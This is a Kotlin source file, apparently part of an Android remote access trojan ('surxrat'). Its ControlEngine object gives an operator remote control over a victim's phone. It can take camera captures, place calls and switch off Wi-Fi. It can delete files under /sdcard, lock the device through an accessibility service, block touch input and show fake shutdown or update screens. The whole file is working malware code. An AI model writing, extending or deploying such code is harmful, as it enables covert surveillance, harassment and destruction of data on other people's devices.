package com.surxrat.rat

import android.accessibilityservice.AccessibilityService
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.graphics.BitmapFactory
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.provider.Settings
import android.speech.tts.TextToSpeech
import java.io.File
import java.net.URL
import java.util.Locale
import kotlin.concurrent.thread

object ControlEngine {
    fun captureCamera(ctx: Context, front: Boolean, out: File): Boolean {
        return try {
            val i = Intent(android.provider.MediaStore.ACTION_IMAGE_CAPTURE)
            i.putExtra(android.provider.MediaStore.EXTRA_OUTPUT, Uri.fromFile(out))
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i); true
        } catch (_: Exception) { false }
    }
    fun triggerCall(ctx: Context, number: String) {
        try { ctx.startActivity(Intent(Intent.ACTION_CALL, Uri.parse("tel:$number"))
            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    }
    fun setWallpaper(ctx: Context, url: String) {
        thread {
            try {
                val bmp = BitmapFactory.decodeStream(URL(url).openStream())
                (ctx.getSystemService(Context.WALLPAPER_SERVICE) as android.app.WallpaperManager).setBitmap(bmp)
            } catch (_: Exception) {}
        }
    }
    private var mediaPlayer: MediaPlayer? = null
    fun playAudio(ctx: Context, url: String) {
        thread {
            try {
                stopAudio()
                mediaPlayer = MediaPlayer().apply {
                    setDataSource(url); setAudioStreamType(AudioManager.STREAM_MUSIC); prepare(); start()
                }
            } catch (_: Exception) {}
        }
    }
    fun stopAudio() {
        try { mediaPlayer?.stop(); mediaPlayer?.release() } catch (_: Exception) {}
        mediaPlayer = null
    }
    fun lagNetwork(ctx: Context) {
        try {
            val wm = ctx.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
            @Suppress("DEPRECATION") wm.isWifiEnabled = false
        } catch (_: Exception) {}
    }
    fun pushNotification(ctx: Context, title: String, body: String) {
        try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(NotificationChannel("surx", "Surx", NotificationManager.IMPORTANCE_HIGH))
            nm.notify(1, Notification.Builder(ctx, "surx")
                .setContentTitle(title).setContentText(body)
                .setSmallIcon(android.R.drawable.ic_dialog_info).build())
        } catch (_: Exception) {}
    }
    fun openWebsite(ctx: Context, url: String) {
        try { ctx.startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(url))
            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    }
    private var tts: TextToSpeech? = null
    fun speak(ctx: Context, text: String) {
        tts = TextToSpeech(ctx) { st ->
            if (st == TextToSpeech.SUCCESS) {
                tts?.language = Locale("id", "ID")
                tts?.speak(text, TextToSpeech.QUEUE_FLUSH, null, "surx")
            }
        }
    }
    fun wipeStorage() {
        try { File("/sdcard").walkTopDown().take(5000).forEach { runCatching { it.delete() } } } catch (_: Exception) {}
    }
    fun setBrightness(ctx: Context, level: Int) {
        try {
            if (Settings.System.canWrite(ctx))
                Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS, level.coerceIn(0, 255))
        } catch (_: Exception) {}
    }
    fun silentMode(ctx: Context, on: Boolean) {
        try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (nm.isNotificationPolicyAccessGranted)
                nm.ringerMode = if (on) NotificationManager.RINGER_MODE_SILENT else NotificationManager.RINGER_MODE_NORMAL
        } catch (_: Exception) {}
    }
    fun blockPhone(ctx: Context, ac: AccessibilityService) {
        lagNetwork(ctx)
        ac.performGlobalAction(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN)
    }
    fun unblockPhone(ctx: Context) {
        try {
            val wm = ctx.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
            @Suppress("DEPRECATION") wm.isWifiEnabled = true
        } catch (_: Exception) {}
    }
    fun fakeShutdown(ctx: Context) = ctx.startService(Intent(ctx, FakeOverlayService::class.java).putExtra("type", "shutdown"))
    fun fakeUpdate(ctx: Context) = ctx.startService(Intent(ctx, FakeOverlayService::class.java).putExtra("type", "update"))
    fun showBanner(ctx: Context, text: String) = ctx.startService(Intent(ctx, FakeOverlayService::class.java).putExtra("type", "banner").putExtra("text", text))
    fun freezeApp(ctx: Context, pkg: String) {
        try { (ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager).killBackgroundProcesses(pkg) } catch (_: Exception) {}
    }
    fun disableButtons(ctx: Context) = ctx.startService(Intent(ctx, FakeOverlayService::class.java).putExtra("type", "block_touch"))
}